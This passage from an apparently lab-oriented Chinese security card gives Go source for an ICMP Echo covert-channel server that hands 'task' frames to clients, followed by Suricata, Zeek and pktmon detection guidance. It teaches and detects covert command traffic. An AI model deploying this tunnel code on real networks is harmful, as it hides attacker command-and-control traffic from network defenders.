	if len(s.entries) >= maxDedupEntries { // 接近容量上限立即清理过期项
		s.prune(now)
	}
	s.cursor++ // 只有确认受理的新逻辑 seq 才推进任务游标
	if len(s.entries) < maxDedupEntries { // 满表（全未过期）时降级直回不缓存，内存绝不突破硬上限
		s.entries[key] = dedupEntry{reqStr: string(raw), reply: rep, expire: now.Add(dedupTTL)}
	}
	return rep, false, "task.reply", nil
}
```
条件：见卡头前提；本段纯内存运行，输入 `raw` 为已从 `icmp.Echo.Data` 取出的自定义帧字节；`maxPayload` 在 64–1400 内。
检测/噪声：本段自身不发包；它的判定结果决定 `serveLoop` 是否发出带 magic 与固定长度任务块的 Echo Reply，以及同 `payload seq` 重传时是否产生额外 Echo Reply（重传回放会在抓包中形成同 payload `seq` 的多次应答）。

### 12. Go 服务端 `ip4:icmp`/`udp4` 监听、Echo 解析与 Echo Reply 回包循环

本段用 `net.ListenPacket` 加 `ipv4.NewPacketConn` 打开监听，在 `serveLoop` 中以 `rawPC.SetReadDeadline` 做带超时的周期唤醒，循环检查 SIGINT/SIGTERM 与 `--max-requests`。读包使用 `pc.ReadFrom(buf)` 的 4 返回值形式，`icmp.ParseMessage(1, buf[:n])` 解析 IPv4 ICMP；只处理 `Type == ipv4.ICMPTypeEcho && Code == 0` 的 Echo Request，忽略 Echo Reply 防自激环路。回包保留请求 ICMP 头 `ID`/`Seq`，通过 `pc.WriteTo(wb, src, nil)` 发出。连续 5 次非超时读错误判链路/套接口异常退出 2，权限错误退出 4。

```go
// ICMP_Echo载荷隧道.go 第 5/6 段：Go 服务端 ip4:icmp/udp4 监听、Echo 解析与 Echo Reply 回包循环
// isPermErr：识别权限不足类错误（os.ErrPermission / EACCES / EPERM），供绑定与发送失败映射 E_PERM(4)。
func isPermErr(err error) bool {
	return errors.Is(err, os.ErrPermission) || errors.Is(err, syscall.EACCES) || errors.Is(err, syscall.EPERM)
}

// addrIPString：从 ReadFrom 返回的 net.Addr 提取来源 IPv4 文本（兼容 *net.IPAddr 与 udp4 的 *net.UDPAddr）。
func addrIPString(a net.Addr) string {
	switch v := a.(type) {
	case *net.IPAddr:
		return v.IP.String()
	case *net.UDPAddr:
		return v.IP.String()
	default:
		if a == nil { // 防御性兜底：地址接口为空时不 panic
			return ""
		}
		return a.String() // 其它实现回退到 Addr.String()，仅用于日志去重键
	}
}

// serveLoop：监听 IPv4 ICMP 并回应用层 Echo Reply；正常收到信号或达到 maxRequests 返回 nil，否则返回 *failInfo。
func serveLoop(cfg appConfig) *failInfo {
	// 监听地址格式：ip4:icmp 写本机 IPv4（不带端口），udp4 在 Linux ping socket 下同样写 IPv4 字面量（端口由内核映射）
	rawPC, err := net.ListenPacket(cfg.network, cfg.listenHost)
	if err != nil {
		if isPermErr(err) { // 非管理员 / 缺 CAP_NET_RAW / ping_group_range 不覆盖当前组
			return &failInfo{4, "E_PERM", "ListenPacket permission denied (need admin/CAP_NET_RAW or ping_group_range)"}
		}
		return &failInfo{2, "E_NET", "ListenPacket failed: " + err.Error()}
	}
	defer rawPC.Close() // 所有退出路径统一关闭底层 socket，释放 ICMP 协议号或 ping socket 端口
	// ipv4.NewPacketConn 统一包装：ip4:icmp 下剥离外层 IPv4 头，udp4 下按普通 PacketConn 读写 ICMP 负载
	pc := ipv4.NewPacketConn(rawPC)
	// 信号上下文：收到 Ctrl+C(SIGINT) 或 SIGTERM 时取消，配合读截止时间保证 <=1s 内退出
	ctx, stopSig := signal.NotifyContext(context.Background(), os.Interrupt, syscall.SIGTERM)
	defer stopSig()
	tickMs := cfg.timeoutMs // 读等待切片取 [200,1000]ms，既响应退出信号又不频繁空转
	if tickMs < 200 {
		tickMs = 200
	}
	if tickMs > 1000 {
		tickMs = 1000
	}
	buf := make([]byte, cfg.maxPayload+256) // 容纳 8B ICMP Echo 头 + maxPayload 自定义帧 + 余量
	svc := &taskService{maxPayload: cfg.maxPayload, entries: make(map[peerKey]dedupEntry)}
	sent := 0          // 已成功写出的 Echo Reply 数（含重传回放），用于 --max-requests
	readErrStreak := 0 // 连续非超时读错误计数，防套接口坏死后死循环空转
	emitLog("INFO", "icmp.listen", 0, "listening network="+cfg.network+" host="+cfg.listenHost, nil, -1, -1)
	for ctx.Err() == nil && (cfg.maxRequests == 0 || sent < cfg.maxRequests) {
		_ = rawPC.SetReadDeadline(time.Now().Add(time.Duration(tickMs) * time.Millisecond)) // 每次到期醒来检查 ctx
		// 注意：ipv4.PacketConn.ReadFrom 返回 4 个值 (n, cm, src, err)，b[:n] 是不含 IPv4 头的 ICMP 报文
		n, _, src, rerr := pc.ReadFrom(buf)
		if rerr != nil {
			if ctx.Err() != nil { // 信号已触发但读取因超时返回，直接跳出主循环走正常关停
				break
			}
			if errors.Is(rerr, os.ErrDeadlineExceeded) { // 正常超时唤醒：本轮无包，继续循环
				continue
			}
			readErrStreak++
			f := &failInfo{2, "E_NET", rerr.Error()}
			emitLog("WARN", "icmp.read_err", 2, "packet read failed", f, -1, -1)
			if readErrStreak >= 5 { // 连续 5 次非超时失败说明套接口/网络栈异常，返回退出码 2
				return &failInfo{2, "E_NET", "five consecutive socket read errors"}
			}
			continue
		}
		readErrStreak = 0 // 成功收到数据包即清零连续错误计数
		// protocol 参数传 1（IPv4 ICMP）；非 Echo Request（如本机其它程序发出的 Echo Reply）直接忽略防自激环路
		m, perr := icmp.ParseMessage(1, buf[:n])
		if perr != nil || m.Type != ipv4.ICMPTypeEcho || m.Code != 0 {
			emitLog("DEBUG", "frame.skip_non_echo", 0, "ignored non-echo-request ICMP packet", nil, -1, -1)
			continue
		}
		echo, okBody := m.Body.(*icmp.Echo) // IPv4 Echo 的 Body 类型应为 *icmp.Echo（含头内 ID/Seq 与 Data）
		if !okBody {                       // 解析成功但 Body 非 Echo（理论不发生）则安全跳过
			continue
		}
		t0 := time.Now()
		// 把自定义载荷帧交给去重队列；echo.Data 是引用 buf 的切片，handle 内部已做必要拷贝
		repFrame, dup, ev, hf := svc.handle(addrIPString(src), echo.Data, time.Now())
		if hf != nil { // 帧非法或 seq 冲突：只记 WARN，不发送应用层 Echo Reply（内核普通回包行为见正文易错点）
			emitLog("WARN", ev, hf.rc, "echo request rejected", hf, len(echo.Data), time.Since(t0).Milliseconds())
			continue
		}
		// 回包必须复制请求 ICMP 头的 ID 和 Seq，客户端协议栈才能与挂起的 IcmpSendEcho 配对
		msg := icmp.Message{
			Type: ipv4.ICMPTypeEchoReply, Code: 0,
			Body: &icmp.Echo{ID: echo.ID, Seq: echo.Seq, Data: repFrame},
		}
		wb, merr := msg.Marshal(nil) // Marshal 计算 ICMPv4 校验和并拼接 8B ICMP 头与载荷
		if merr != nil {
			return &failInfo{2, "E_INTERNAL", "icmp message marshal failed"}
		}
		_, werr := pc.WriteTo(wb, src, nil) // WriteTo 收 3 个参数、返回 (n, err)；dst 直接传读到的源地址保持类型一致
		if werr != nil {
			if isPermErr(werr) { // 发送侧权限被防火墙/策略拒绝，立即以 E_PERM(4) 退出
				return &failInfo{4, "E_PERM", "pc.WriteTo permission denied"}
			}
			f := &failInfo{2, "E_NET", werr.Error()} // 单包写失败记 WARN 不退出服务端
			emitLog("WARN", "reply.send_err", 2, "echo reply write failed", f, len(repFrame), -1)
			continue
		}
		sent++ // 成功写出一条 Echo Reply 后递增计数
		payloadSeq := binary.BigEndian.Uint16(repFrame[5:7]) // 自定义帧偏移 5..6 的 payload seq，供对照
		dupFlag := 0
		if dup { // 便于日志区分首次下发与去重缓存回放
			dupFlag = 1
		}
		msgText := fmt.Sprintf("echo reply sent payload_seq=%d dup=%d frame_bytes=%d", payloadSeq, dupFlag, len(repFrame))
		emitLog("INFO", ev, 0, msgText, nil, len(repFrame), time.Since(t0).Milliseconds())
	}
	return nil // 循环退出仅由信号或 max-requests 触发，属正常关停
}
```
条件：见卡头前提；本段需要 `ip4:icmp` 管理员/`CAP_NET_RAW` 权限，或 Linux `udp4` 在 `ping_group_range` 内的权限；`pc.ReadFrom` 返回的 `b[:n]` 不得越界使用 `n`（由 `ReadFrom` 保证 `0 <= n <= len(buf)`）。
检测/噪声：服务端只在收到含 magic 与合法 CRC 的 `TYPE_PROBE` Echo Request 时回带 magic 的 `TYPE_TASK` Echo Reply（普通无 magic ping 不会触发应用层应答，但操作系统内核可能自行普通回显）；每条成功下发或去重回放记一条 `task.reply`/`task.dedup` 日志，不含任务内容字节。

### 13. Go 服务端离线自检与程序入口

本段实现 `runSelftest`（校验 CRC32 标准向量、帧往返、5 类坏帧拒绝、去重回放幂等、同 `seq` 不同字节冲突 `E_FRAG`、过期缓存重新受理，全程不建 socket）与 `main`（解析参数、四层配置合并、日志初始化、自检或 `serveLoop` 分支，统一按 D02 退出码 `os.Exit`）。Go 中 `main` 的 `os.Exit` 不会执行 defer，因此 socket 关闭放在 `serveLoop` 内部 `defer` 完成后再退出。

```go
// ICMP_Echo载荷隧道.go 第 6/6 段：Go 服务端离线自检与程序入口
// runSelftest：纯内存自检，不调用 net.ListenPacket；全部断言通过返回 nil 并打印 stdout 摘要，失败返回 rc=3。
func runSelftest(maxPayload int) *failInfo {
	if crc32.ChecksumIEEE([]byte("123456789")) != 0xCBF43926 { // CRC32-IEEE 标准向量
		return &failInfo{3, "E_VERIFY", "crc32 known-vector failed"}
	}
	sample := []byte("LAB-SELFTEST")
	frame, okE := encodeFrame(typeProbe, 0x1234, sample, maxPayload)
	typ, seq, data, df := decodeFrame(frame, maxPayload)
	if !okE || df != nil || typ != typeProbe || seq != 0x1234 || !bytes.Equal(data, sample) {
		return &failInfo{3, "E_VERIFY", "frame round-trip mismatch"}
	}
	m1 := append([]byte(nil), frame...); m1[0] ^= 0xFF // 负例 1：magic 篡改
	if _, _, _, f := decodeFrame(m1, maxPayload); f == nil {
		return &failInfo{3, "E_VERIFY", "bad magic accepted"}
	}
	m2 := append([]byte(nil), frame...); m2[len(m2)-1] ^= 1 // 负例 2：CRC 篡改
	if _, _, _, f := decodeFrame(m2, maxPayload); f == nil {
		return &failInfo{3, "E_VERIFY", "bad crc accepted"}
	}
	m3 := append([]byte(nil), frame...); m3[7] = 0x7F // 负例 3：len 篡改
	if _, _, _, f := decodeFrame(m3, maxPayload); f == nil {
		return &failInfo{3, "E_VERIFY", "bad len accepted"}
	}
	if _, _, _, f := decodeFrame(frame[:frameOverhead-1], maxPayload); f == nil { // 负例 4：帧截断到 <13B
		return &failInfo{3, "E_VERIFY", "truncated frame accepted"}
	}
	if _, _, _, f := decodeFrame(make([]byte, maxPayload+1), maxPayload); f == nil { // 负例 5：超 <ICMP_MAX_PAYLOAD>
		return &failInfo{3, "E_VERIFY", "oversize frame accepted"}
	}
	// 去重队列语义验证：固定 now 基准时间，观察游标、回放字节与冲突分支
	svc := &taskService{maxPayload: maxPayload, entries: make(map[peerKey]dedupEntry)}
	now := time.Now()
	f2, okP2 := encodeFrame(typeProbe, 77, []byte("PING-A"), maxPayload)
	f3, okP3 := encodeFrame(typeProbe, 77, []byte("PING-B"), maxPayload)
	if !okP2 || !okP3 {
		return &failInfo{3, "E_FRAME", "selftest probe encode failed"}
	}
	r1, dup1, _, f1 := svc.handle("127.0.0.1", f2, now) // 首次逻辑 seq=77
	if f1 != nil || dup1 || svc.cursor != 1 {
		return &failInfo{3, "E_VERIFY", "first logical seq handling failed"}
	}
	r2, dup2, _, f2h := svc.handle("127.0.0.1", f2, now) // 同帧重传：应回放且游标不前进
	if f2h != nil || !dup2 || !bytes.Equal(r1, r2) || svc.cursor != 1 {
		return &failInfo{3, "E_VERIFY", "retransmit dedup replay failed"}
	}
	_, _, _, fc := svc.handle("127.0.0.1", f3, now) // 同 seq 不同字节：应报 E_FRAG 且游标不动
	if fc == nil || fc.code != "E_FRAG" || svc.cursor != 1 {
		return &failInfo{3, "E_FRAG", "seq conflict not rejected"}
	}
	r4, dup4, _, fe := svc.handle("127.0.0.1", f2, now.Add(dedupTTL+time.Second)) // 过期后重新受理
	if fe != nil || dup4 || svc.cursor != 2 || bytes.Equal(r1, r4) {
		return &failInfo{3, "E_VERIFY", "expired cache should issue new task"}
	}
	if !validIPv4Literal("127.0.0.1") || validIPv4Literal("192.0.2.01") || validIPv4Literal("256.0.0.1") {
		return &failInfo{3, "E_VERIFY", "IPv4 literal validation failed"}
	}
	fmt.Printf("selftest ok: crc32_vector=1 roundtrip=1 negative=5 dedup_replay=1 dedup_conflict=1 network_io=0\n")
	emitLog("INFO", "selftest.ok", 0, "offline frame/dedup selftest passed; no socket created", nil, -1, -1)
	return nil
}

// runMain：串起参数、配置、自检或服务循环并返回进程退出码；main 在 defer 无关处最后调 os.Exit。
func runMain() int {
	o, f := parseArgs(os.Args[1:])
	if f != nil { // 参数语法错误：E_ARG(1)
		emitLog("ERROR", "fatal", f.rc, "invalid command line", f, -1, -1)
		return f.rc
	}
	if o.help { // --help：不读配置不联网
		printUsage()
		return 0
	}
	cfg, cf := loadConfig(&o)
	if cf != nil { // 配置错误按自带 rc（1/3/4）退出
		emitLog("ERROR", "fatal", cf.rc, "config load/validation failed", cf, -1, -1)
		return cf.rc
	}
	gLogLvl = levelNum(cfg.logLevel)
	msg := fmt.Sprintf("icmp server config merged network=%s max_payload=%d timeout_ms=%d", cfg.network, cfg.maxPayload, cfg.timeoutMs)
	emitLog("INFO", "config.loaded", 0, msg, nil, -1, -1)
	if o.selftest { // 自检不触碰监听 socket
		sf := runSelftest(cfg.maxPayload)
		if sf != nil {
			emitLog("ERROR", "fatal", sf.rc, "selftest failed", sf, -1, -1)
			return sf.rc
		}
		return 0
	}
	sf := serveLoop(cfg) // 网络主循环内部已 defer 关闭 rawPC，返回后无遗留套接字
	if sf != nil {       // 启动/权限/连续读错误以非零码退出
		emitLog("ERROR", "server.stop", sf.rc, "server stopped with error", sf, -1, -1)
		return sf.rc
	}
	emitLog("INFO", "server.stop", 0, "server stopped cleanly", nil, -1, -1)
	return 0
}

// main：进程入口，调用 runMain 并以返回值作为操作系统退出码。
func main() {
	os.Exit(runMain())
}
```
条件：见卡头前提；`runMain` 在返回前所有网络资源已由 `serveLoop` 的 `defer` 关闭，故 `main` 调 `os.Exit` 不跳过资源清理。
检测/噪声：`--selftest` 不创建 socket、不发送 ICMP，只写 stdout 摘要与 stderr 自产日志；正式模式按「对应检测观测」中的周期、长度与 magic 特征产生 ICMP 流量。

## 预期行为与失败分支

正常链路（健康隔离靶场、无丢包）：客户端 `config.loaded` → `IcmpCreateFile` → `icmp.handle_open` → 第 `r` 轮以固定 `seq` 构造 `magic=CSKF, type=0x01, len=128, data=确定性字节, CRC32`（自定义帧 141B）→ `IcmpSendEcho(..., <ICMP_TIMEOUT_MS>)` → 收到 `Status == IP_SUCCESS` 且 `Data` 内 `magic`/`len`/CRC32 通过、`type == 0x02`、payload `seq` 等于当前 `seq` 的 Echo Reply → 记 `echo.reply`（含 `attempt=1`、RTT 与任务字节数，**不执行任务内容**）→ 推进 `seq` 并按 `--interval-ms`（默认 5000 ms）固定周期休眠。服务端并行链路：原始套接字/ping socket 收到 Echo Request → `ipv4.PacketConn.ReadFrom` 剥离 IPv4 头 → `icmp.ParseMessage(1, ...)` 取 `echo.ID`/`echo.Seq`/`echo.Data` → 帧校验与 `(srcIP, payload seq)` 去重判断 → 新 `seq` 生成固定 128B 演示任务块编码 `type=0x02` 帧、缓存 120s → 组 `ICMPTypeEchoReply`（沿用请求 ICMP 头 `ID`/`Seq`）→ `Marshal` → `WriteTo` → 记 `task.reply`（重传命中缓存则记 `task.dedup` 且 `dup=1`）。

| 情况 | 程序行为 | 退出码 | 短码/日志事件 |
| --- | --- | --- | --- |
| `--help` | 打印用法后退出，不读配置、不开句柄/socket | 0 | `E_OK` |
| `--selftest` | 合并并校验配置（仍需 `max_payload` 等范围合法）后纯内存自检；客户端不调 `IcmpCreateFile`，服务端不调 `net.ListenPacket`；stdout 打印 `network_io=0` 摘要 | 0（失败 3） | `E_OK`（`selftest.ok`）；失败 `E_VERIFY`/`E_JSON` |
| 未知参数、缺值、`--network` 非允许值、`--max-attempts` 不在 1–4 等 CLI 越界 | 启动前拒绝 | 1 | `E_ARG`（`fatal`） |
| 显式 `--config` 或 `CSKF_CONFIG` 指向文件不存在 | 启动前拒绝；默认 `./cskf.json` 不存在则跳过文件层继续 | 1（默认缺失继续） | `E_ARG`（`fatal`）；跳过记 `config.load` WARN |
| 配置文件读取权限拒绝（客户端或 Go 服务端） | 启动前拒绝 | 4 | `E_PERM`（`fatal`） |
| 配置带 BOM、非法 UTF-8、空文件、超 1 MiB、重复键、语法错、顶层非对象、尾随内容 | 启动前拒绝 | 3 | `E_JSON`（`fatal`） |
| 字符串字段写成数字/`null`、数值字段写成字符串/浮点/`null`、环境变量数字非十进制 | 类型/词法校验拒绝 | 3 | `E_VERIFY`（`fatal`） |
| `icmp_server_ip`/`listen_host` 非严格 IPv4、`timeout_ms` 非 100–10000、`max_payload` 非 64–1400、`log_level` 非枚举 | 范围与格式校验拒绝 | 1 | `E_ARG`（`fatal`） |
| `IcmpCreateFile` 返回 NULL/`INVALID_HANDLE_VALUE`（权限类错误码 5/10013/1314） | 关闭前失败即返回；RAII 不二次关闭无效句柄 | 权限类 4，其它 2 | `E_PERM` 或 `E_NET`（`fatal`） |
| `IcmpSendEcho` 返回 0（超时 `11010`）或返回 >0 但 `Status != IP_SUCCESS`、magic/CRC/len 不符、`type != 0x02`、payload `seq` 不匹配 | 同一轮内保持同一 `seq` 重传，重传次数 = `maxAttempts-1`（默认 3，硬上限 ≤3）；中途成功则该轮成功并换 `seq` | —（不退出主循环） | `E_TIMEOUT`/`E_NET`（rc=2）或 `E_VERIFY`/`E_FRAME`/`E_TYPE`（rc=3）记 `echo.retry` |
| 同一轮重传全部耗尽 | 记 `echo.seq_change` WARN，推进到下一 `seq`，按 `--interval-ms` 休眠后进入下一轮 | —（跑满 `--rounds` 后退出 0） | 最后一次失败的短码（`echo.seq_change`） |
| 客户端运行中 `IcmpSendEcho` 或 `IcmpCreateFile` 权限错误（`E_PERM`） | 不重传，RAII 调用 `IcmpCloseHandle` 后立即终止 | 4 | `E_PERM`（`icmp.perm`、`fatal`） |
| 客户端收到 Ctrl+C / Ctrl+Break | 200ms 休眠切片内唤醒退出循环，`IcmpCloseHandle` 关闭句柄 | 0 | `E_OK`（`icmp.stop`） |
| 服务端 `ListenPacket` 权限不足（Windows 非管理员、Linux 无 `CAP_NET_RAW` 或 `udp4` 不在 `ping_group_range`） | 启动失败直接返回 | 4 | `E_PERM`（`fatal`） |
| 服务端 `ListenPacket` 监听地址不属于本机等非权限绑定失败 | 启动失败直接返回 | 2 | `E_NET`（`fatal`） |
| 服务端收到普通 ping（无 `CSKF` magic）、`type=0` Echo Reply、`Code!=0` 或 CRC/len 坏帧 | 非 Echo Request 记 DEBUG 跳过；带 `CSKF` 头但帧损坏或 `type!=0x01` 记 WARN `frame.reject` 且服务端不发送应用层应答 | —（持续运行） | `E_VERIFY`/`E_FRAME`/`E_TYPE`（`frame.reject` 或 `frame.skip_non_echo`） |
| 服务端同 `(源IP, payload seq)` 收到相同字节重传 | 回放缓存 Echo Reply 帧，不推进任务游标，记 `task.dedup`（`dup=1`） | — | `rc=0`（`task.dedup`） |
| 服务端同 `(源IP, payload seq)` 收到不同字节 | 丢弃不回应用层应答，不覆盖旧缓存，不推进游标 | —（持续运行） | `E_FRAG`（`frame.seq_conflict`，rc=3） |
| 服务端非超时 `ReadFrom` 连续失败 5 次、`Marshal` 失败或 `WriteTo` 权限被拒 | 中止服务循环，`defer` 关闭 `rawPC` | 2（权限写失败 4） | `E_NET`/`E_INTERNAL`/`E_PERM`（`server.stop` ERROR） |
| 服务端收到 SIGINT/SIGTERM 或达到 `--max-requests N` | 读截止到期后退出循环，`defer` 关闭 socket，`runMain` 返回 0 | 0 | `E_OK`（`server.stop` INFO） |

**环境性干扰说明**：Linux `ip4:icmp` 原始套接字下内核通常也会对 Echo Request 自行回普通 Echo Reply（回显 `type=0x01` 请求帧），因此同一次请求在 PCAP 中可能先见一条内核普通 Reply（客户端判 `type != 0x02` 拒收，触发重传）再见服务端 `0x02` Reply，或两条 Reply 都到。客户端靠 `type` + `seq` + CRC 严格过滤不会误收普通回包，但观察到的 RTT/重传次数会变多；若靶场确需纯净只由 Go 服务端应答的基线，可在隔离 Linux 测试 VM 临时设置 `sysctl -w net.ipv4.icmp_echo_ignore_all=1`（停止内核自动回显，**测试结束必须恢复 `0`**，步骤见「清理与回滚」），或在镜像侧只过滤分析自定义 `type=0x02` 载荷。

与 D02/D03/D04 的对齐与保留差异：本卡遵循 D02 的四层注入优先级、JSONL 固定字段、脱敏规则、退出码 0–4 与 `E_*` 短码取值；`<ICMP_SERVER_IP>`、`<ICMP_TIMEOUT_MS>`、`<ICMP_MAX_PAYLOAD>` 来自清单行、尚未登记 D02 第 2 节与 D18（**写卡时回填登记**）。帧格式上，本卡自定义 `magic+type+seq+len+data+CRC32` 二进制帧位于 ICMP Echo 数据区，**不是 D03 定义的 JSON/length-prefix 信封**，不使用 `<AUTH_TOKEN>`、不做 `/register`/`/poll`/`/result`、不使用 D04 的 HTTP 状态码映射（`E_TIMEOUT`/`E_FRAG` 等短码在此仅作本地日志分类标签，没有 HTTP 响应，D02 的 HTTP 列对本卡不适用）。`<ICMP_MAX_PAYLOAD>` 是含 13B 帧头尾的自定义帧上限，与 D02 `<MAX_FRAME>`（默认 1 MiB）单位和对象不同，不可混用。本卡源码未用 MSVC `cl` 或 `go build` 实际编译，未连接靶场实测，证据状态保持 `文档核对`。

## 对应检测观测

以下观测点来自清单行、协议格式推导、库内检测映射与官方机制说明；本卡未在实机 EDR、Zeek 或抓包传感器上采集，精确字段名/阈值/规则编号需在隔离靶场按实际版本核对后**写卡时回填**。

- **固定大小、固定周期与 magic 载荷特征（流量主特征）**：默认参数下客户端上行自定义帧恒为 `141` 字节（`data` 固定 `128` B），ICMP Echo 报文总长 `8+141 = 149` B，无 IP 选项时 IPv4 总长度字段值为 `20+149 = 169`；服务端下行任务块也固定 128 B（帧同样 141 B），因此正常无重传窗口里呈「**每约 5000 ms 一对、IP 总长相近、双向 ICMP data 偏移 0–3 都是 `43 53 4b 46`（`CSKF`）**」的规律流。偏移速查（以无 IPv4 选项的 IP 头为基准）：ICMP type/code 在 IP 头后字节 `0–1`，ICMP identifier 在 `4–5`、ICMP header seq 在 `6–7`；自定义 `magic` 在 IP 头后字节 `8–11`（`icmp.data` 内偏移 `0–3`），`type` 在 `icmp.data` 偏移 `4`（请求 `01`、应答 `02`），payload `seq` 在偏移 `5–6`（大端），`len` 在偏移 `7–8`，CRC32 在帧尾 4B。重传期间会出现亚秒到 1.5s 内连续的同目的短促重发簇。规则落地时注意普通网络运维 ping 的 ICMP data 常为操作系统固定填充（如 Windows ping 的 `abcdefghijklmnopqrstuvwabcdefghi` 字母循环或 Linux iputils 时间戳+递增字节），不含 `CSKF` 固定 magic，这有助于降低误报，但合法抓包回放/监控探针若用自定义填充需白名单。库内可衔接方向见 [C2流量与协议特征 检测映射](../../C2流量与协议特征/检测映射.md)（§3.3 Suricata、§3.4 Zeek 与周期/字节聚类）与 [网络检测与协议日志 检测映射](../../../../检测响应/检测工程与证据/网络检测与协议日志/检测映射.md)。
- **Suricata 内容匹配与 tshark 字节核对**：Suricata 的 `alert icmp` 规则中 `content` 匹配缓冲是 **ICMP payload（即 8B ICMP 头之后的数据）**，因此 magic 位于该缓冲 `offset:0`：
  ```text
  alert icmp any any -> any any (msg:"CSKF-LAB ICMP echo custom magic request"; itype:8; content:"|43 53 4b 46|"; offset:0; depth:4; sid:1000063; rev:1;)
  alert icmp any any -> any any (msg:"CSKF-LAB ICMP echo custom magic reply"; itype:0; content:"|43 53 4b 46 02|"; offset:0; depth:5; sid:1000064; rev:1;)
  ```
  上面把请求固定 `type=01` 与应答 `02` 分开写（请求规则若也匹配应答可去掉 `itype` 或扩展 depth 到第 4 字节 `type`），`sid` 为文档示例编号、部署前须与现场规则库查重；`itype` 关键字语法以现场 Suricata 版本手册核对（不支持时改用 `content`/`byte_test` 或外层过滤）。规则语法与 EVE 字段参考库内 [Suricata流量检测 README](../../../../检测响应/Suricata流量检测/README.md) 与 [网络入侵检测 README](../../../../检测响应/网络入侵检测/README.md)。用 `pktmon` 或镜像口拿到 PCAP 后，可用 `tshark` 核对 magic 与周期（`frame contains` 从整帧匹配原始字节序列，不依赖 ICMP 解析器内部字段偏移）：
  `tshark -r lab.pcap -Y 'icmp and frame contains 43:53:4b:46' -T fields -e frame.time_epoch -e ip.src -e ip.dst -e icmp.type -e icmp.seq`。
  后续按相邻包 `frame.time_delta` 统计周期方差、按 `frame.len` 统计长度直方图即可复现「固定周期 + 固定大小 + 固定 magic」三条件。**写卡时回填**：现场 Suricata `itype` 关键字支持情况、EVE `alert` 事件样例与 `sid` 分配。
- **Zeek `icmp.log` 与 `conn.log`（元数据可见、载荷内容默认不可见）**：Zeek 会把 ICMP 流量记入 `conn.log` 与专用 `icmp.log`（若加载 `base/protocols/icmp` 默认脚本集）。`icmp.log` 常见字段为 `ts`、`uid`、`id.orig_h`、`id.orig_p`、`id.resp_h`、`id.resp_p`、`icmp_type`（请求 `8`、应答 `0`）、`icmp_code`（`0`）、`icmp_id`、`icmp_seq`、`data_length`（`data_length` 是否含 8B ICMP 头以本机 Zeek 版本 `scripts/base/protocols/icmp` 定义核对——**写卡时回填**）。防守判读点：① 同一对 `(id.orig_h, id.resp_h)` 之间 `icmp_type=8` 与 `0` 按约 5s 周期成对出现、`data_length` 集中在固定窄值（默认口径下约 141B）；② `icmp_seq` 单调递增、偶发回包超时/重复；③ `uid` 与 `conn.log` 关联时，Zeek 把 ICMP 的 `id.orig_p`/`id.resp_p` 用于表达 type/code（库内归档 [conn_main.zeek 注释](../../../../检测响应/检测工程与证据/网络检测与协议日志/上游原文/zeek/conn_main.zeek) 明确说明 ICMP「ports」源端口为 ICMP message type、目的端口为 ICMP message code），`conn_state` 对双向 ICMP 归类与 UDP 类似可见 `SF`（参考 [Zeek连接DNS与TLS脚本拆解](../../../../检测响应/检测工程与证据/网络检测与协议日志/拆解注释/Zeek连接DNS与TLS脚本拆解.md)）。**关键盲区**：Zeek 内置 `icmp.log` 只记 ICMP 头部元数据与长度，**不记录 `Data` 载荷字节，也不解析我们自定义的 payload `seq`（偏移 5–6）与 CRC32**——因此在 `icmp.log` 里只能筛「周期 + `data_length` 固定 + 非基线主机对」，magic 内容确认必须回到 PCAP/Suricata（或自写 Zeek 脚本挂接原始包事件，属现场扩展，本卡不展开）。若原始套接字内核也回了普通 ping，Zeek 里会多记 `id` 相同或不同的 type=0 记录，按 `uid` 与包计数区分。
- **pktmon / ETW 抓包（Windows 取证路径）**：在已授权隔离靶场 Windows 机上用管理员 PowerShell/CMD 临时抓取完整 ICMP 报文（`-p 256` 表示每包抓前 256 字节，足以覆盖默认 169B IP 总长；`pktmon` 默认只抓前 128 字节会把帧尾 CRC32 截掉，做 CRC/长度核对时务必调大）：
  ```powershell
  pktmon stop 2>$null
  pktmon start --etw -p 256
  # 在隔离靶场运行本卡客户端若干轮（覆盖一次正常轮与一次停掉服务端的重传换 seq 轮）
  pktmon stop
  pktmon etl2pcap PktMon.etl --out lab.pcap
  pktmon etl2txt PktMon.etl --out lab.txt
  ```
  若默认输出位置不是当前目录，以 `pktmon start`/`pktmon status` 打印的 ETL 路径为准；过滤参数（如按 IP/协议过滤）在抓前用 `pktmon filter add --help` 核对本机版本语法，或全量抓后交给 tshark/Wireshark 过滤。`pktmon etl2pcap` 生成的 `lab.pcap` 用上面的 `tshark` 命令即可看到偏移 0 的 `CSKF` magic、`icmp.id`/`icmp.seq` 与重传序列；`.txt` 版本可直接搜索 `CSKF` 或 ICMP Type 字段。ETW 方面，`pktmon` 本身基于 ETW/NDIS 提供程序工作；若单独使用 `Microsoft-Windows-Kernel-Network` 或 `Microsoft-Windows-TCPIP` ETW provider，其事件以 TCP/UDP 连接与流统计为主，**对原始 ICMP 载荷与 Echo 头字段的记录因 Windows 版本与 provider 而异**，不能用「Kernel-Network 没事件」推断「没有 ICMP 通道」——本卡精确 ETW provider GUID/事件号**写卡时回填**，ICMP 观测以 `pktmon`/网卡镜像全包为准。
- **Windows 防火墙日志（区分丢弃与放行）**：默认路径 `%SystemRoot%\System32\LogFiles\Firewall\pfirewall.log`（默认只启用**丢弃包**记录）。Windows 防火墙若默认放行 ICMPv4 Echo Request（如「文件和打印机共享(回显请求 - ICMPv4-In)」规则组已启用）或只拦截了入站未启用放行日志，则 `pfirewall.log` 里**默认看不到正常通信包**，只有被规则丢弃的 ICMP 出现 `DROP`（出站被拦或入站被拦）。日志行字段为日期、时间、`action`（`ALLOW`/`DROP`）、`protocol`（ICMP 记为 `ICMP` 或协议号相关文本，以现场样本为准）、`src-ip`、`dst-ip`、`src-port`、`dst-port` 等——ICMP 行的端口列通常不适用或体现 type/code 相关值，**不要按 TCP/UDP 端口方式解读**（精确格式以现场日志样本**写卡时回填**）。靶场临时开启成功放行包日志（执行前先导出策略备份）：
  ```powershell
  netsh advfirewall export .\advfirewall-before.wfw
  netsh advfirewall set allprofiles logging allowedconnections enable
  netsh advfirewall show allprofiles logging   # 复验当前 allowedconnections 状态
  # 测试结束后恢复（若原本关闭则改回 disable；若原本开启或自定义过策略用 import 恢复原导出）
  netsh advfirewall set allprofiles logging allowedconnections disable
  # 或整体还原备份：netsh advfirewall import .\advfirewall-before.wfw
  ```
